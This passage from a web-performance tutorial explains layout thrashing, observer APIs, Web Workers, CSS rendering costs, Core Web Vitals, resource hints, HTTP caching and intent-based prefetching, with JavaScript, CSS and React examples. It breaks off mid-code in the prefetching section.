At 60 frames per second the browser has **about 16.7 ms per frame** for all of this *plus* your JavaScript. Go over and the frame is dropped, which the user sees as stutter ("jank").

**The rule of thumb:** the further left in the pipeline a change starts, the more expensive it is. Layout changes are costly because one element's size can move everything after it.

### Build it: avoid layout thrashing

Normally the browser **batches** your DOM changes and calculates layout once, just before painting. But if you **read** a layout value (like `offsetHeight`) right after **writing** a style, the browser must calculate layout **immediately** to give you a correct answer. This is called a **forced synchronous layout**.

Do that in a loop and you get **layout thrashing**: one forced layout per iteration.

```js
// BAD: read → write → read → write ... forces layout on EVERY iteration
for (const box of boxes) {
  const width = box.offsetWidth;            // READ  (forces layout)
  box.style.width = `${width * 2}px`;       // WRITE (invalidates layout)
}

// GOOD: all reads first, then all writes → one layout
const widths = boxes.map(box => box.offsetWidth);              // READ phase
boxes.forEach((box, i) => { box.style.width = `${widths[i] * 2}px`; }); // WRITE phase
```

**Properties and methods that force layout** when styles have changed include: `offsetWidth/Height/Top/Left`, `clientWidth/Height`, `scrollTop/Height`, `getBoundingClientRect()`, `getComputedStyle()`, `innerText`, and `focus()`.

Batch DOM insertions too. Build off-screen with a `DocumentFragment` and insert once:

```js
const fragment = document.createDocumentFragment();
for (const item of items) {
  const li = document.createElement('li');
  li.textContent = item.name;
  fragment.append(li);
}
list.append(fragment);   // one insertion, one layout
```

### Build it: a read/write scheduler

When many independent pieces of code read and write layout (widgets, plugins, components), you can't manually order them. The fix is to **queue** reads and writes and run all reads, then all writes, once per frame. This is the idea behind the `fastdom` library:

```js
const reads = [], writes = [];
let scheduled = false;

function flush() {
  scheduled = false;
  reads.splice(0).forEach(fn => fn());     // all measurements first (one layout at most)
  writes.splice(0).forEach(fn => fn());    // then all mutations
}
function schedule() {
  if (!scheduled) { scheduled = true; requestAnimationFrame(flush); }
}
export const measure = fn => { reads.push(fn); schedule(); };
export const mutate  = fn => { writes.push(fn); schedule(); };

// usage: each widget measures and mutates without knowing about the others
measure(() => {
  const h = panel.offsetHeight;
  mutate(() => { tooltip.style.transform = `translateY(${h}px)`; });
});
```

### How to see it in DevTools

1. DevTools → **Performance** → record while interacting.
2. Look for **purple "Layout" blocks**, especially ones marked with a red triangle: "Forced reflow is a likely performance bottleneck".
3. Click one to see the JavaScript line that caused it.

Turn on **Rendering → Paint flashing** to see green rectangles over everything being repainted.

### Pitfalls

- **Animating `top`, `left`, `width` or `height`** triggers layout every frame. Animate `transform` and `opacity` instead ([topic 19](#19-css-performance)).
- **Reading layout in scroll handlers**, then writing styles, is thrashing 60 times per second.
- **Assuming frameworks prevent this.** React batches its own DOM writes, but a `useLayoutEffect` that reads and writes in a loop thrashes just the same.

### When not to use it

This topic is a mental model, not a technique, so the "when not" is about effort: **don't micro-optimize style changes that run once.** A single forced layout on a button click costs a millisecond. Hunt thrashing in loops, scroll and resize handlers, animations and large lists, where the cost multiplies, and only after a Performance trace shows it.

### Practice

1. Create 1,000 boxes and run the bad loop above. Record a Performance trace and find the forced reflow warnings. Fix it and compare.
2. Turn on Paint flashing and hover over buttons on a site you use. Which ones repaint large areas?
3. Animate a box with `left` and then with `transform: translateX()`. Compare the traces.

Stuck? See the [hints and solutions for this topic](#s16-the-rendering-pipeline-and-layout-thrashing).

---

## 17. Observers: Intersection, Resize and Mutation

### The problem

For years, the only way to know "is this element on screen?", "did this element change size?" or "did someone change the DOM?" was to **poll**: listen to `scroll` and `resize` on `window` and measure elements with `getBoundingClientRect()` in the handler. That runs constantly, forces layout ([topic 16](#16-the-rendering-pipeline-and-layout-thrashing)), and still misses changes that don't come from scrolling or resizing the window (a sidebar collapsing, a font loading, content being added).

Browsers now have three **observer** APIs that answer these questions efficiently. They're Baseline everywhere and should replace most scroll and resize handlers you'll ever write.

### How it works

All three share one shape: create an observer with a callback, `observe()` targets, and the browser calls you **asynchronously, in batches, only when something changed**.

| Observer | Answers | Fires | Typical uses |
|---|---|---|---|
| `IntersectionObserver` | "How much of this element is inside the viewport (or a container)?" | When visibility crosses a threshold you set | Lazy loading, infinite scroll, "viewed" analytics, pausing off-screen video, sticky-header detection |
| `ResizeObserver` | "What size is this element now?" | After layout, when an observed element's size changes | Responsive components, charts that redraw to fit, virtual list row measurement, auto-growing textareas |
| `MutationObserver` | "What changed in this part of the DOM?" | After DOM changes, in a microtask | Reacting to third-party widgets, building dev tools, watching attributes on elements you don't control |

Why they're cheap: the browser already computes intersections and sizes as part of rendering. The observers just report what it already knows, at the right point in the frame, instead of making you force a fresh layout.

### Build it: `IntersectionObserver` for "seen" analytics and lazy work

```js
// Report an impression once per element when at least half of it has been visible for 1 second.
function trackImpressions(elements, report) {
  const timers = new Map();

  const observer = new IntersectionObserver((entries) => {
    for (const entry of entries) {
      const el = entry.target;
      if (entry.isIntersecting) {
        timers.set(el, setTimeout(() => {
          report(el.dataset.id);
          observer.unobserve(el);                   // once is enough: stop watching
          timers.delete(el);
        }, 1000));
      } else {
        clearTimeout(timers.get(el));               // scrolled away too soon
        timers.delete(el);
      }
    }
  }, { threshold: 0.5 });                           // "intersecting" = at least 50% visible

  elements.forEach(el => observer.observe(el));
  return () => { observer.disconnect(); timers.forEach(clearTimeout); };
}
```

Options worth knowing:
- `root`: the scrolling container to measure against (default: the viewport).
- `rootMargin`: grow or shrink the root, such as `'400px'` to start loading **before** an element is visible ([topic 12](#12-infinite-scroll)).
- `threshold`: a number or an array (`[0, 0.25, 0.5, 1]`) of visibility ratios that trigger callbacks.

### Build it: `ResizeObserver` for components that respond to their own size

Media queries respond to the **viewport**. But a card component can be in a wide main column on one page and a narrow sidebar on another. It should respond to **its own width**:

```js
const observer = new ResizeObserver((entries) => {
  for (const entry of entries) {
    const width = entry.contentBoxSize[0].inlineSize;     // logical width, works for vertical text too
    entry.target.dataset.size = width < 400 ? 'small' : width < 800 ? 'medium' : 'large';
  }
});
document.querySelectorAll('.card').forEach(card => observer.observe(card));
```

```css
.card[data-size="small"] .details { display: none; }
```

For pure styling, **CSS container queries** now do this without any JavaScript (`container-type: inline-size` plus `@container (width < 400px) { … }`), so prefer them. Use `ResizeObserver` when JavaScript must react: redrawing a canvas chart, recalculating a virtual list, positioning a tooltip.

### Build it: `MutationObserver` for DOM you don't control

```js
// Wait for a third-party widget to insert its button, then enhance it.
function waitForElement(selector, { root = document.body, signal } = {}) {
  return new Promise((resolve, reject) => {
    const existing = root.querySelector(selector);
    if (existing) return resolve(existing);

    const observer = new MutationObserver(() => {
      const el = root.querySelector(selector);
      if (el) { observer.disconnect(); resolve(el); }
    });
    observer.observe(root, { childList: true, subtree: true });
    signal?.addEventListener('abort', () => { observer.disconnect(); reject(signal.reason); }, { once: true });
  });
}

const chatButton = await waitForElement('#vendor-chat-button', { signal: AbortSignal.timeout(10_000) });
chatButton.setAttribute('aria-label', 'Open support chat');
```

`observe()` options choose what to watch: `childList` (nodes added or removed), `attributes` (with an optional `attributeFilter: ['class']`), `characterData` (text changes) and `subtree` (the whole tree below `root`, not just direct children).

### React version: a reusable `useElementSize` hook

```tsx
import { useCallback, useState } from 'react';

export function useElementSize<T extends HTMLElement>() {
  const [size, setSize] = useState({ width: 0, height: 0 });

  // A callback ref runs when the element mounts (node) and unmounts (null).
  // React 19 lets a callback ref return a cleanup function.
  const ref = useCallback((node: T | null) => {
    if (!node) return;
    const observer = new ResizeObserver(([entry]) => {
      const { inlineSize: width, blockSize: height } = entry.contentBoxSize[0];
      setSize(prev => (prev.width === width && prev.height === height ? prev : { width, height }));
    });
    observer.observe(node);
    return () => observer.disconnect();
  }, []);

  return [ref, size] as const;
}

function ResponsiveChart() {
  const [ref, { width }] = useElementSize<HTMLDivElement>();
  return <div ref={ref}>{width > 0 && <svg width={width} height={width / 2} aria-label="Sales chart" />}</div>;
}
```

The `prev === … ? prev : …` check matters: returning the same object tells React nothing changed, so a size that didn't really change doesn't trigger a re-render.

### Pitfalls

- **"ResizeObserver loop completed with undelivered notifications."** If your callback changes the size of an observed element, the browser has to deliver another notification in the same frame. It stops after a limit and reports this error. Avoid resizing the observed element itself, or defer the change with `requestAnimationFrame`. Error trackers often show this message; it's usually harmless but means your callback is fighting layout.
- **Forgetting to disconnect.** Observers keep their targets and callbacks alive. Call `disconnect()` (or `unobserve()`) on cleanup, or you have a memory leak ([topic 24](#24-memory-leaks-finding-and-fixing-them)).
- **Doing heavy work in `MutationObserver` callbacks** with `subtree: true` on `document.body`. On a busy page that can be thousands of records per second. Observe the smallest root possible, filter early, and disconnect when done.
- **Assuming `IntersectionObserver` fires immediately on `observe()`.** It does fire an initial callback, asynchronously, with the current state. Don't rely on synchronous results.
- **`isIntersecting` with `threshold: 0` and zero-size elements.** An empty sentinel `<div>` with no height can behave inconsistently. Give sentinels at least `1px` of height.

### When not to use it

- **Styling based on size:** use CSS container queries.
- **Scroll-linked animations** (a progress bar that tracks scroll position exactly): IntersectionObserver only reports threshold crossings. CSS scroll-driven animations (`animation-timeline: scroll()`) or a `rafThrottle`d scroll handler fit better.
- **Watching your own application state through the DOM** with `MutationObserver`. If your code changed the DOM, your code already knows; use events or state instead. `MutationObserver` is for DOM you **don't** control.

### Practice

1. Replace a scroll handler in one of your projects that checks element visibility with an `IntersectionObserver`. Compare a Performance trace before and after.
2. Build impression tracking: an element counts as "seen" when 50% visible for 1 second. Verify with fast scrolling that nothing is counted twice or too early.
3. Build an auto-growing `<textarea>` and a canvas chart that redraws to fit its container, both with `ResizeObserver`. Then rebuild the textarea with CSS `field-sizing: content` (in all three engines only since 2026, so keep a fallback).

Stuck? See the [hints and solutions for this topic](#s17-observers-intersection-resize-and-mutation).

---

## 18. Keeping the main thread free: chunking and Web Workers

### The problem

JavaScript, style, layout, paint and **handling user input** all share **one main thread**. If your code runs for 500 ms without stopping (parsing a large file, filtering 200,000 rows, building a chart), the browser can't respond to clicks or key presses for that half second. The page feels frozen.

Any task over **50 ms** counts as a **long task**. Long tasks are the main cause of poor responsiveness (the INP metric in [topic 20](#20-core-web-vitals-measuring-what-users-feel)).

### How it works

The browser can only handle input or paint **between** tasks. So there are two ways to keep it responsive: make each task short (split the work and give the browser a turn in between), or run the work somewhere else (a worker thread). Splitting is simpler and keeps DOM access; workers give true parallelism but can't touch the DOM.

### Build it: split the work and yield

Break the work into chunks and **give control back to the browser** between chunks, so it can handle input and paint. That's called **yielding to the main thread**.

```js
function yieldToMain() {
  if (globalThis.scheduler?.yield) return scheduler.yield();   // Chrome 129+, Firefox 142+; not Safari (Dec 2026)
  return new Promise(resolve => setTimeout(resolve, 0));       // fallback everywhere
}

async function processInChunks(items, processItem) {
  let lastYield = performance.now();
  for (const item of items) {
    processItem(item);
    if (performance.now() - lastYield > 50) {   // worked for 50 ms: let the browser breathe
      await yieldToMain();
      lastYield = performance.now();
    }
  }
}
```

`scheduler.yield()` is better than `setTimeout` because your remaining work goes back to the **front** of the queue rather than the back, so other scripts don't jump ahead of it. Use feature detection, as above: `scheduler.yield()` shipped in Chrome 129 and Firefox 142, but Safari doesn't support it yet, so it is not Baseline.

For low-priority work (analytics, prefetching, warming caches), `requestIdleCallback` runs your code only when the browser is idle. Chrome and Firefox support it; Safari has it only behind a flag in Technology Preview, so feature-detect it and fall back to `setTimeout`:

```js
const whenIdle = globalThis.requestIdleCallback
  ? cb => requestIdleCallback(cb, { timeout: 2000 })   // run within 2 s even if never idle
  : cb => setTimeout(cb, 200);

whenIdle(() => warmSearchIndex());
```

### Build it: Web Workers, a second thread

For truly heavy computation, move it **off the main thread entirely**. A **Web Worker** runs JavaScript on a separate thread. It can't touch the DOM; it talks to the page by sending messages.

```js
// worker.js: runs on a separate thread
self.onmessage = (event) => {
  const { rows, query } = event.data;
  const q = query.toLowerCase();
  const matches = rows.filter(row => row.name.toLowerCase().includes(q));
  self.postMessage(matches);
};
```

```js
// main.js
const worker = new Worker(new URL('./worker.js', import.meta.url), { type: 'module' });

worker.onmessage = (event) => renderResults(event.data);   // UI stays responsive meanwhile
worker.postMessage({ rows: allRows, query: 'phone' });
```

**How messages work:** data sent with `postMessage` is **copied** (using the structured clone algorithm), not shared. Copying a huge array takes time too. For large binary data (images, audio, `ArrayBuffer`s), pass it as **transferable**, which moves ownership with no copy:

```js
worker.postMessage(buffer, [buffer]);   // buffer is now unusable on this side, with zero copying
```

### What belongs in a worker

| Good fit | Bad fit |
|---|---|
| Parsing large CSV or JSON files | Anything touching the DOM |
| Searching and filtering huge datasets | Tiny tasks (message overhead outweighs the gain) |
| Image processing, compression | Code needing synchronous answers |
| Syntax highlighting, Markdown rendering | |
| Encryption, hashing, diffing | |

Libraries like **Comlink** make workers feel like calling ordinary async functions.

### Pitfalls

- **Copy cost.** Sending 100 MB to a worker and back can take longer than doing the work. Send only what's needed, or transfer buffers.
- **Chunks that are still too big.** Measure: each chunk should stay well under 50 ms on a *slow phone*, not your laptop. DevTools → Performance → CPU throttling (4× or 6× slowdown) simulates one.
- **Yielding inside React rendering doesn't work.** For slow React updates, use `useTransition` or `useDeferredValue` (see [06-react-guide.md](./06-react-guide.md)), which let React interrupt rendering itself.

### When not to use it

- **Work that is already fast.** If the whole job takes 10 ms, chunking adds complexity and overhead for nothing. Measure on a throttled CPU first.
- **Workers for DOM-heavy work.** Rendering a big table is DOM work; a worker can't help. Reduce the DOM instead (virtualization, [topic 11](#11-virtual-scrolling-windowing)).
- **Workers when the data transfer dominates.** Copying 200 MB to a worker to filter it may take longer than filtering on the main thread. Keep the data *in* the worker and send only queries and results.

### Practice

1. Filter 500,000 generated rows on every keystroke and feel the input lag. Move the filtering to a worker and compare.
2. Process 1 million items with and without `processInChunks`, and check DevTools for long tasks.
3. Parse a large CSV file chosen with `<input type="file">` inside a worker, posting progress messages back.

Stuck? See the [hints and solutions for this topic](#s18-keeping-the-main-thread-free-chunking-and-web-workers).

---

## 19. CSS performance

### The problem

CSS decides how much rendering work each change causes. The same visual effect can cost almost nothing or force full layout and paint every frame.

### How it works

Every CSS change re-enters the rendering pipeline ([topic 16](#16-the-rendering-pipeline-and-layout-thrashing)) at some step. Changing `width` starts at Layout; changing `color` starts at Paint; changing `transform` or `opacity` on an element with its own layer can skip straight to Composite. CSS performance is mostly about **choosing properties that enter the pipeline late** and **limiting how much of the page each change affects**.

### Build it: animate only `transform` and `opacity`

These two properties can be handled by the **compositor**, often on the GPU, without layout or paint:

```css
/* BAD: layout every frame */
.panel.open { left: 0; transition: left 300ms; }

/* GOOD: compositor only */
.panel { transform: translateX(-100%); transition: transform 300ms ease; }
.panel.open { transform: translateX(0); }
```

| Want to animate | Use instead |
|---|---|
| Position (`top`, `left`) | `transform: translate()` |
| Size (`width`, `height`) | `transform: scale()` (or animate a wrapper) |
| Visibility (`display`) | `opacity` |

### `will-change`: use sparingly

```css
.card:hover { will-change: transform; }
```

This tells the browser to prepare a separate layer ahead of time. Each layer uses GPU memory, though. Applying `will-change` to hundreds of elements can make performance *worse*. Use it only for elements about to animate, and remove it afterward.

### Build it: `contain` and `content-visibility`

```css
.widget { contain: layout paint; }
```

`contain` promises the browser that this element's insides don't affect the layout or painting of anything outside it, so changes inside stay inside.

```css
.article-section {
  content-visibility: auto;
  contain-intrinsic-size: auto 800px;   /* estimated height while not rendered */
}
```

`content-visibility: auto` (Baseline since September 2024) **skips rendering of off-screen sections entirely** until they scroll near the viewport. For long pages (documentation, feeds, comment threads) it can cut initial rendering time dramatically, with one line of CSS. `contain-intrinsic-size` gives skipped sections a placeholder height so the scrollbar doesn't jump.

> Try `content-visibility: auto` **before** building virtual scrolling for medium-sized lists. It keeps all elements in the DOM, so Ctrl+F and screen readers still work.

### Other CSS habits

- **Keep selectors simple.** Deeply nested or universal selectors (`.a .b .c div *`) make style recalculation slower on big DOMs.
- **Avoid expensive effects on large or animating areas:** large `box-shadow`, `filter: blur()` and `backdrop-filter` are costly to paint.
- **Respect motion preferences:**

```css
@media (prefers-reduced-motion: reduce) {
  *, *::before, *::after {
    animation-duration: 0.01ms !important;
    animation-iteration-count: 1 !important;
    transition-duration: 0.01ms !important;
    scroll-behavior: auto !important;
  }
}
```

### Pitfalls

- **`will-change` everywhere** wastes memory and can slow things down.
- **`content-visibility` without `contain-intrinsic-size`** makes the scrollbar jump as sections render.
- **Assuming CSS animations are always smooth.** A CSS animation of `width` still triggers layout every frame.

### When not to use it

- **`will-change` and layer promotion "just in case".** Only for elements that are about to animate.
- **`content-visibility: auto` on content above the fold** or on small elements: it can delay rendering of what the user sees first, and the bookkeeping isn't free.
- **`contain: size` on elements whose size depends on their content**: they collapse to zero.
- **Rewriting all your selectors for speed.** Selector matching is rarely the bottleneck in modern browsers; measure "Recalculate Style" in a trace before refactoring CSS.

### Practice

1. Build a slide-in side panel with `left`, then with `transform`. Compare Performance traces.
2. Add `content-visibility: auto` to sections of a very long page and compare initial render time in DevTools.
3. Use DevTools → **Layers** to see which elements got their own compositor layer.

Stuck? See the [hints and solutions for this topic](#s19-css-performance).

---

## 20. Core Web Vitals: measuring what users feel

### The problem

"Make it faster" is not actionable. You need to know **which** kind of slow your users experience, measured on their real devices.

### How it works: the three Core Web Vitals

| Metric | Measures | Good | User's question |
|---|---|---|---|
| **LCP**: Largest Contentful Paint | When the largest visible element (hero image, headline) finishes rendering | ≤ 2.5 s | "Is it loading?" |
| **INP**: Interaction to Next Paint | How long the page takes to visually respond to clicks, taps and key presses (roughly the worst interaction during the visit) | ≤ 200 ms | "Is it responding?" |
| **CLS**: Cumulative Layout Shift | How much content jumps around unexpectedly | ≤ 0.1 | "Is it stable?" |

INP replaced the older FID (First Input Delay) metric in 2024. Thresholds are judged at the **75th percentile** of real page visits: 75% of visits should be "good".

### What causes each, and how to fix it

**LCP: slow main content**
- Slow server response → caching, a CDN, server-side rendering
- Hero image discovered late → reference it directly in HTML (not via JS or CSS), add `fetchpriority="high"`, and never `loading="lazy"` on it
- Large images → modern formats (AVIF, WebP), responsive `srcset` ([topic 21](#21-loading-performance-resource-hints-images-and-http-caching))
- Render-blocking CSS and JS → inline critical CSS, `defer` scripts

**INP: slow responses to input**
- Long tasks → chunking and yielding, Web Workers ([topic 18](#18-keeping-the-main-thread-free-chunking-and-web-workers))
- Expensive event handlers → show immediate visual feedback, then do the heavy work (`useTransition` in React)
- Huge DOM and re-renders → virtualization, memoization, `content-visibility`
- Heavy third-party scripts → audit them and load them later

**CLS: layout jumps**
- Images and videos without dimensions → always set `width`/`height` or `aspect-ratio`
- Ads, embeds and banners inserted above content → reserve their space in advance
- Web fonts swapping → `font-display` plus fallback font metric overrides (`size-adjust`)
- Content inserted after load → use skeletons of the final size

### Lab data vs field data

| | Lab data | Field data |
|---|---|---|
| Source | Lighthouse, DevTools, a test run | Real users' browsers (RUM) |
| Good for | Debugging, before-and-after comparisons | Knowing what users really experience |
| Limitation | Your fast laptop and network aren't your users' | Harder to debug individual causes |

### Build it: measuring in real browsers

The `web-vitals` library from Google reports the metrics from real visits:

```js
import { onLCP, onINP, onCLS } from 'web-vitals';

function sendToAnalytics(metric) {
  navigator.sendBeacon('/analytics', JSON.stringify({
    name: metric.name, value: metric.value, rating: metric.rating, id: metric.id,
  }));
}

onLCP(sendToAnalytics);
onINP(sendToAnalytics);
onCLS(sendToAnalytics);
```

`navigator.sendBeacon` is designed for analytics: it still delivers the data while the page is closing.

**Know which browsers your numbers come from.** The metrics rest on browser APIs that not every engine has. LCP and INP can be measured in Chrome, Firefox and (since Safari 26.2, December 2025) Safari, but CLS depends on the Layout Instability API, which only Chromium browsers implement. So your CLS field data describes Chromium users only, and Google's public field data (the Chrome UX Report) is Chrome-only for every metric. If many of your users are on iPhones, your dashboards say less about them than you think; test layout stability on a real iPhone by eye.

You can also watch for slow frames directly. The older Long Tasks API (`longtask`) tells you *that* a task was long; the newer **Long Animation Frames** API (`long-animation-frame`, Chrome 123+, not yet in Firefox or Safari) also tells you *which scripts* caused it, which is far more useful for debugging INP in the field:

```js
if (PerformanceObserver.supportedEntryTypes.includes('long-animation-frame')) {
  new PerformanceObserver(list => {
    for (const entry of list.getEntries()) {
      if (entry.duration < 100) continue;
      const culprits = entry.scripts.map(s => `${s.sourceURL || s.invoker} (${Math.round(s.duration)} ms)`);
      console.warn(`Slow frame: ${Math.round(entry.duration)} ms, blocking ${Math.round(entry.blockingDuration)} ms`, culprits);
    }
  }).observe({ type: 'long-animation-frame', buffered: true });
} else {
  new PerformanceObserver(list => {
    for (const entry of list.getEntries()) console.warn(`Long task: ${Math.round(entry.duration)} ms`);
  }).observe({ type: 'longtask', buffered: true });
}
```

The `web-vitals` library's "attribution" build (`web-vitals/attribution`) gives you the element and the interaction behind each metric. Send that to your RUM backend ([topic 31](#31-observability-error-tracking-rum-and-source-maps)) and you can see *which* button has bad INP for *which* users.

### Pitfalls

- **Optimizing the Lighthouse score instead of users.** A 100 score on your laptop means little if real users on mid-range phones see 5-second LCP. Check field data (Chrome UX Report, PageSpeed Insights, your own RUM).
- **Testing only on fast hardware.** Use CPU and network throttling, or a real mid-range Android phone.
- **Ignoring INP on single-page apps.** SPAs often load fast and then respond slowly to every click.

### When not to use it

Core Web Vitals are a **proxy** for user experience, not the experience itself. Don't use them as the only measure:
- **Logged-in apps** (dashboards, editors) care more about task-specific timings ("time to open a document", "search response time"). Add custom metrics with `performance.mark()` and `performance.measure()`.
- **Don't chase a perfect score** at the cost of features users need. Aim for "good" at the 75th percentile, then spend effort where users actually wait.

### Practice

1. Run PageSpeed Insights on a site you use. Compare its field data with its lab data.
2. Add `web-vitals` to a project and log the metrics while interacting.
3. Create a CLS problem on purpose (an image without dimensions above text), measure it, then fix it.

Stuck? See the [hints and solutions for this topic](#s20-core-web-vitals-measuring-what-users-feel).

---

## 21. Loading performance: resource hints, images and HTTP caching

### The problem

Before a page can show anything, the browser must discover, download and process HTML, CSS, JavaScript, fonts and images. Each extra round trip on a mobile network can cost hundreds of milliseconds.

### How it works

A page load is a chain of discoveries: the HTML reveals CSS and scripts, the CSS reveals fonts and background images, the scripts reveal data requests. Every link in that chain costs at least one round trip. Loading performance is about **shortening the chain** (let the browser discover important resources earlier), **shrinking each link** (smaller files, modern formats), and **skipping links entirely** (caching).

### Build it: resource hints tell the browser what's coming

```html
<!-- Start connecting early (DNS, TCP, TLS) to an origin you'll use soon -->
<link rel="preconnect" href="https://images.example-cdn.com">

<!-- Download now, at high priority: needed for THIS page but discovered late -->
<link rel="preload" href="/fonts/inter.woff2" as="font" type="font/woff2" crossorigin>

<!-- Download at low priority: probably needed for the NEXT page -->
<link rel="prefetch" href="/js/checkout.js">

<!-- Download, parse and compile an ES module early, at high priority, WITHOUT running it yet -->
<link rel="modulepreload" href="/js/app.js">
```

| Hint | When to use | Risk if overused |
|---|---|---|
| `preconnect` | A third-party origin needed early (CDN, API) | Wasted connections; limit to 2–4 origins |
| `preload` | Critical resources discovered late (fonts, hero image in CSS) | Competes with other critical resources and can slow the page |
| `prefetch` | Likely next navigation | Wasted bandwidth on mobile data plans |

### Build it: scripts that don't block the parser

```html
<script src="app.js" defer></script>        <!-- downloads in parallel, runs after HTML is parsed, in order -->
<script src="analytics.js" async></script>  <!-- downloads in parallel, runs as soon as it arrives, any order -->
<script type="module" src="main.js"></script> <!-- modules are deferred by default -->
```

A plain `<script>` in `<head>` with neither attribute **blocks** HTML parsing until it downloads and runs.

### Build it: images, often the heaviest part of a page

```html
<img
  src="shoe-800.jpg"
  srcset="shoe-400.jpg 400w, shoe-800.jpg 800w, shoe-1600.jpg 1600w"
  sizes="(max-width: 600px) 100vw, 50vw"
  width="800" height="600"
  alt="Blue running shoe, side view"
  loading="lazy"
  decoding="async">

<picture>
  <source srcset="hero.avif" type="image/avif">
  <source srcset="hero.webp" type="image/webp">
  <img src="hero.jpg" alt="Team at work" width="1600" height="900" fetchpriority="high">
</picture>
```

- **`srcset` + `sizes`**: the browser picks the smallest file that looks sharp on this screen.
- **`<picture>`**: serve modern formats (AVIF, WebP) with a JPEG fallback.
- **`width` + `height`**: reserve space and prevent layout shift.
- **`fetchpriority="high"`**: for the main above-the-fold image only.

### Build it: blur-up placeholders (LQIP)

Even with lazy loading and modern formats, a large image takes time on a slow network. A **low-quality image placeholder** shows a tiny, blurred version (often under 1 KB, inlined as a data URL or a CSS gradient) at the final size, then fades in the real image. The page feels complete instantly, and nothing shifts. A 16-pixel-wide image stretched to full size already looks blurred, because browsers smooth images when they scale them up.

```html
<div class="blur-up" style="aspect-ratio: 4 / 3; background-image: url('data:image/webp;base64,UklGR...')">
  <img src="photo-800.avif" alt="Lake at sunrise" width="800" height="600" loading="lazy" decoding="async">
</div>
```

```css
.blur-up { background-size: cover; overflow: hidden; }
.blur-up img { width: 100%; height: auto; opacity: 0; transition: opacity 300ms; }
.blur-up img.loaded { opacity: 1; }
```

```js
for (const img of document.querySelectorAll('.blur-up img')) {
  const show = () => img.classList.add('loaded');
  if (img.complete) show();                       // already cached
  else img.addEventListener('load', show, { once: true });
}
```

The placeholder data usually comes from your image pipeline at build time (tools generate a tiny thumbnail, a dominant color, or a compact "BlurHash" string). Frameworks build this in: Next.js `<Image placeholder="blur">`, for example. Keep the real image's `width`/`height` so the layout is reserved even before the placeholder paints, and never use a blur-up for the LCP image if it delays the real image's request.

### Build it: HTTP caching, because the fastest request is the one you don't make

The server controls caching with response headers:

```text
# Fingerprinted build files (app.3f9a2c.js): cache for a year, never revalidate
Cache-Control: public, max-age=31536000, immutable

# HTML: always check for a new version
Cache-Control: no-cache

# API data that can be slightly stale
Cache-Control: max-age=60, stale-while-revalidate=300

# Private, per-user data: never store in shared caches
Cache-Control: private, no-store
```

| Directive | Meaning |
|---|---|
| `max-age=N` | Fresh for N seconds; use without asking the server |
| `no-cache` | Store it, but **check with the server** before every use (it does *not* mean "don't cache") |
| `no-store` | Don't store it anywhere |
| `immutable` | Will never change; don't even check |
| `stale-while-revalidate=N` | After expiry, use the stale copy for up to N more seconds while refreshing in the background |
| `private` | Only the user's browser may cache it, not CDNs |

**Revalidation:** with `ETag` (a version fingerprint) or `Last-Modified`, the browser asks "has this changed since version X?" (`If-None-Match`). If not, the server answers **`304 Not Modified`** with no body, which is much cheaper than re-downloading.

**The standard strategy:** fingerprinted assets (filenames containing a content hash) get `immutable` caching for a year, and HTML gets `no-cache`. A deploy changes the HTML, which points at new filenames.

### Pitfalls

- **Caching HTML for a long time** means users never see your deploy.
- **Caching unfingerprinted assets** (`app.js` with no hash) for long periods serves old code with new HTML, which breaks the page.
- **Preloading everything** makes everything high priority, so nothing is.
- **Serving desktop-sized images to phones** is one of the most common causes of slow LCP.

### When not to use it

- **`preload` for resources the browser already discovers early** (a `<script>` in the HTML head). It adds nothing and can reorder priorities badly.
- **`preconnect` to origins you might not use.** Each idle connection costs the device CPU and battery, and browsers close unused ones after a few seconds.
- **Long `max-age` on anything without a content hash in its name.** You can't take it back once it's in users' caches.

### Practice

1. In DevTools → Network, reload a site twice and compare: which requests show "(memory cache)", "(disk cache)", or `304`?
2. Convert a large JPEG to AVIF and WebP and compare file sizes.
3. Add `srcset` to an image and watch which file the browser picks as you resize the window (with "Disable cache" on).

Stuck? See the [hints and solutions for this topic](#s21-loading-performance-resource-hints-images-and-http-caching).

---

## 22. Prefetching on intent and perceived speed

### The problem

Users don't experience your load times; they experience **waiting**. The gap between "I clicked" and "I see the page" is what feels slow. Most of that gap is spent downloading code and data that you could have predicted the user would need.

Desktop users typically hover over a link for a few hundred milliseconds before clicking it. On a touch screen, there's a `pointerdown` roughly 100 ms before the `click`. A product card scrolled into view is a strong hint it might be opened. That's free time to start work early.

**Prefetching** means: *start loading what the user is likely to need next, before they ask for it.* Done well, navigation feels instant. Done badly, you waste users' data plans and slow down what they're doing now.

### How it works

Prefetching is a bet. Each strategy trades **certainty** for **head start**:

| Signal | Certainty | Head start | Good for |
|---|---|---|---|
| `pointerdown` / `touchstart` | Very high | ~100 ms | Everything: almost no waste |
| Hover (`pointerenter`) for ~65 ms | High | A few hundred ms | Links and buttons on desktop |
| Keyboard focus | High | Varies | Keyboard users, menus |
| Element scrolled into the viewport | Medium | Seconds | Lists of links, product cards |
| After page load, when idle | Low | Long | The one or two most common next pages |
| Speculation Rules `prerender` | Depends on rule | Page appears instantly | Multi-page sites, very likely next pages |

What can you prefetch?
- **Code**: the next route's JavaScript chunk (`import()` it early; module loading is cached, [topic 15](#15-lazy-loading-and-code-splitting)).
- **Data**: the API response the next page needs (warm your data cache, [topic 5](#5-data-caching-deduplication-and-stale-while-revalidate)).
- **Documents**: a whole next page for multi-page sites (`<link rel="prefetch">` or Speculation Rules).
- **Images**: the hero image of the next page (`new Image().src = url`).

**Perceived speed** is the other half: even when you can't prefetch, you can make waiting feel shorter. Respond to the click instantly (pressed state, route transition starts, skeleton of the next page), keep the old page visible until the new one is ready, and show progress for anything over a second ([topic 9](#9-loading-empty-and-error-states)).

### Build it: prefetch on intent

```js
const prefetched = new Set();

function prefetchRoute(href) {
  if (prefetched.has(href)) return;
  // Respect the user's data-saver preference where the browser exposes it (Chromium only).
  if (navigator.connection?.saveData) return;
  prefetched.add(href);

  const route = routes[new URL(href, location.href).pathname];
  if (!route) return;
  // A prefetch is a guess: if it fails, forget it quietly and let the real navigation try again.
  const forget = () => prefetched.delete(href);
  route.loadCode().catch(forget);            // e.g. () => import('./pages/product.js')
  route.loadData?.(href).catch(forget);      // e.g. warm the query cache
}

function onIntent(event) {
  const link = event.target.closest?.('a[data-prefetch]');
  if (link) prefetchRoute(link.href);
}

// Hover with a short delay, so sweeping the mouse across a menu doesn't prefetch everything
let hoverTimer;
document.addEventListener('pointerover', (e) => {
  clearTimeout(hoverTimer);
  hoverTimer = setTimeout(() => onIntent(e), 65);
});
document.addEventListener('pointerdown', onIntent);   // strongest signal, covers touch
document.addEventListener('focusin', onIntent);       // keyboard users

// Viewport: prefetch links that stay visible, when the browser is idle
